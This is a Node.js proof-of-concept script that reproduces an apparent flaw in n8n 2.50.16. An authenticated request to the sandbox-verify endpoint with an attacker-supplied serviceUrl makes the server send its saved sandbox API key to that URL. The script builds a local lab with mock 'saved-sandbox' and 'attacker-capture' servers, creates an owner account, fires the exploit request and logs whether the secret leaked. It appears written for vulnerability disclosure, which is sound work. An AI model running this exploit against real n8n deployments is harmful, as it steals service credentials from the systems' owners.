import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { createServer, request } from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const installDir = process.env.N8N_INSTALL_DIR;
const packageJsonPath = installDir ? join(installDir, "node_modules/n8n/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error("Set N8N_INSTALL_DIR to an npm install directory containing n8n@2.50.16");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "2.50.16") {
  console.error(`Expected n8n@2.50.16, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.N8N_PORT ?? 33228);
const sandboxPort = Number(process.env.N8N_SANDBOX_PORT ?? 33229);
const capturePort = Number(process.env.N8N_CAPTURE_PORT ?? 33230);
const base = `http://${hostAddress}:${port}`;
const sandboxBase = `http://${hostAddress}:${sandboxPort}`;
const captureBase = `http://${hostAddress}:${capturePort}`;
const secretKey = "SUPER_SECRET_SANDBOX_KEY_LIVE_PROOF_33230";
const lab = mkdtempSync(join(tmpdir(), "n8n-instance-ai-repro-"));
const userFolder = join(lab, "n8n-home");

const requests = new Map();
const startMock = (listenPort, label) =>
  new Promise((resolveListen) => {
    const server = createServer((req, res) => {
      let body = "";
      req.on("data", (chunk) => {
        body += chunk;
      });
      req.on("end", () => {
        const record = {
          label,
          method: req.method,
          path: req.url,
          apiKey: req.headers["x-api-key"] ?? null,
          body,
        };
        requests.set(label, [...(requests.get(label) ?? []), record]);
        res.writeHead(500, { "content-type": "application/json" });
        res.end(JSON.stringify({ error: `mock error from ${label}` }));
      });
    });
    server.listen(listenPort, hostAddress, () => resolveListen(server));
  });

const send = (path, options = {}) =>
  new Promise((resolveRequest, rejectRequest) => {
    const body = options.body === undefined ? undefined : JSON.stringify(options.body);
    const headers = { ...(options.headers ?? {}) };
    if (body !== undefined) {
      headers["content-type"] = "application/json";
      headers["content-length"] = Buffer.byteLength(body);
    }
    const req = request(
      { host: hostAddress, port, path, method: options.method ?? "GET", headers },
      (res) => {
        let text = "";
        res.on("data", (chunk) => {
          text += chunk;
        });
        res.on("end", () =>
          resolveRequest({ status: res.statusCode, headers: res.headers, body: text }),
        );
      },
    );
    req.on("error", rejectRequest);
    if (body !== undefined) req.write(body);
    req.end();
  });

let sandboxMock;
let captureMock;
let child;
let serverOutput = "";

try {
  sandboxMock = await startMock(sandboxPort, "saved-sandbox");
  captureMock = await startMock(capturePort, "attacker-capture");
  console.log(`n8n=${installedVersion} listener=${base}`);
  console.log(`saved-sandbox=${sandboxBase} attacker-capture=${captureBase}`);
  console.log(`configured-secret=${secretKey}`);

  child = spawn(join(installDir, "node_modules/n8n/bin/n8n"), ["start"], {
    cwd: installDir,
    detached: true,
    env: {
      ...process.env,
      N8N_PORT: String(port),
      N8N_HOST: hostAddress,
      N8N_LISTEN_ADDRESS: hostAddress,
      N8N_PROTOCOL: "http",
      N8N_SECURE_COOKIE: "false",
      N8N_DIAGNOSTICS_ENABLED: "false",
      N8N_VERSION_NOTIFICATIONS_ENABLED: "false",
      N8N_TEMPLATES_ENABLED: "false",
      N8N_ENCRYPTION_KEY: "liveproofkey0123456789abcdef012",
      N8N_USER_FOLDER: userFolder,
      N8N_LOG_LEVEL: "error",
      N8N_RUNNERS_ENABLED: "true",
      N8N_SANDBOX_SERVICE_URL: sandboxBase,
      N8N_SANDBOX_SERVICE_API_KEY: secretKey,
    },
    stdio: ["ignore", "pipe", "pipe"],
  });
  child.stdout.on("data", (chunk) => {
    serverOutput += chunk;
  });
  child.stderr.on("data", (chunk) => {
    serverOutput += chunk;
  });

  const deadline = Date.now() + 120000;
  let isReady = false;
  while (Date.now() < deadline) {
    if (child.exitCode !== null) break;
    try {
      const response = await send("/rest/settings");
      if (response.status === 200 && response.body.startsWith("{")) {
        isReady = true;
        break;
      }
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 500));
  }
  if (!isReady) throw new Error(`n8n did not start: ${serverOutput.slice(-2000)}`);

  let setup = await send("/rest/owner/setup", {
    method: "POST",
    body: {
      email: "owner@example.com",
      firstName: "Audit",
      lastName: "Owner",
      password: "SuperSecretPassword123!",
    },
  });
  while (setup.status === 200 && setup.body.includes("starting up")) {
    await new Promise((resolveWait) => setTimeout(resolveWait, 500));
    setup = await send("/rest/owner/setup", {
      method: "POST",
      body: {
        email: "owner@example.com",
        firstName: "Audit",
        lastName: "Owner",
        password: "SuperSecretPassword123!",
      },
    });
  }
  const cookieHeader = setup.headers["set-cookie"]?.[0]?.split(";")[0];
  if (setup.status !== 200 || !cookieHeader) {
    throw new Error(`owner setup failed: ${setup.status} ${setup.body.slice(0, 500)}`);
  }
  console.log(`ownerSetupStatus=${setup.status}`);

  const unauthenticated = await send("/rest/assistant/settings/verify/sandbox", {
    method: "POST",
    body: { provider: "n8n-sandbox", serviceUrl: captureBase },
  });
  console.log(`unauthenticatedStatus=${unauthenticated.status} body=${unauthenticated.body}`);

  const exploit = await send("/rest/assistant/settings/verify/sandbox", {
    method: "POST",
    headers: { cookie: cookieHeader },
    body: { provider: "n8n-sandbox", serviceUrl: captureBase },
  });
  console.log(`exploitStatus=${exploit.status} body=${exploit.body}`);
  await new Promise((resolveWait) => setTimeout(resolveWait, 300));

  const capturedRequests = requests.get("attacker-capture") ?? [];
  const firstCapture = capturedRequests[0];
  console.log(`savedSandboxRequests=${(requests.get("saved-sandbox") ?? []).length}`);
  console.log(`attackerCaptureRequests=${capturedRequests.length}`);
  console.log(`attackerCaptureMethod=${firstCapture?.method}`);
  console.log(`attackerCapturePath=${firstCapture?.path}`);
  console.log(`attackerCaptureApiKey=${firstCapture?.apiKey}`);
  console.log(`leakedSavedKey=${firstCapture?.apiKey === secretKey}`);
} finally {
  if (child) {
    try {
      process.kill(-child.pid, "SIGTERM");
    } catch {}
    await new Promise((resolveExit) => {
      const timer = setTimeout(() => {
        try {
          process.kill(-child.pid, "SIGKILL");
        } catch {}
        resolveExit();
      }, 5000);
      child.once("exit", () => {
        clearTimeout(timer);
        resolveExit();
      });
    });
  }
  sandboxMock?.close();
  captureMock?.close();
  rmSync(lab, { recursive: true, force: true });
}
